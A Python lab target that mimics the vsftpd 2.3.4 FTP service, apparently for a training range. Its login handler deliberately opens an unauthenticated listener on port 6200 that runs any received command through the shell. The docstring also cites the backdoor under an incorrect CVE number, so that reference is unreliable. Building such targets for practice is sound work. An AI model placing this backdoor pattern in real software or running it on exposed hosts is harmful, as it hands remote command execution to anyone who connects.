#!/usr/bin/env python3
"""
Virtual range target: FTP service mimicking Metasploitable 2's vsftpd 2.3.4,
INCLUDING the real backdoor behavior: a username ending in ":)" opens a
command listener on port 6200 (CVE-2011-2099 style). Own-sandbox target —
authorized by construction.
"""
import socket
import socketserver
import threading
import subprocess
import sys

FTP_PORT = 2121
BACKDOOR_PORT = 6200


class BackdoorHandler(socketserver.BaseRequestHandler):
    def handle(self):
        self.request.sendall(b"220 (vsFTPd 2.3.4)\r\n")
        while True:
            data = self.request.recv(1024)
            if not data:
                return
            line = data.decode("utf-8", "replace").strip()
            if line.upper().startswith("USER"):
                user = line.split(None, 1)[1] if len(line.split(None, 1)) > 1 else ""
                self.request.sendall(b"331 Please specify the password.\r\n")
                if user.endswith(":)"):
                    # The real CVE-2011-2099 behavior: spawn the shell listener
                    threading.Thread(target=open_backdoor, daemon=True).start()
                    print(f"[ftp] backdoor ARMED by user {user!r}", flush=True)
            elif line.upper().startswith("PASS"):
                self.request.sendall(b"530 Login incorrect.\r\n")
            elif line.upper().startswith("QUIT"):
                self.request.sendall(b"221 Goodbye.\r\n")
                return
            else:
                self.request.sendall(b"500 Unknown command.\r\n")


def open_backdoor():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", BACKDOOR_PORT))
    s.listen(1)
    print(f"[backdoor] listening on {BACKDOOR_PORT}", flush=True)
    conn, addr = s.accept()
    conn.sendall(b"--- vsFTPd backdoor shell ---\n")
    while True:
        conn.sendall(b"$ ")
        cmd = conn.recv(1024).decode("utf-8", "replace").strip()
        if not cmd:
            break
        try:
            out = subprocess.run(cmd, shell=True, capture_output=True, timeout=5).stdout.decode("utf-8", "replace")
        except Exception as e:
            out = f"error: {e}"
        conn.sendall((out or "(no output)\n").encode())
    conn.close()
    s.close()


class ThreadedTCPServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True


if __name__ == "__main__":
    server = ThreadedTCPServer(("0.0.0.0", FTP_PORT), BackdoorHandler)
    print(f"[ftp] vsftpd-2.3.4-sim on :{FTP_PORT} (backdoor on :{BACKDOOR_PORT})", flush=True)
    server.serve_forever()
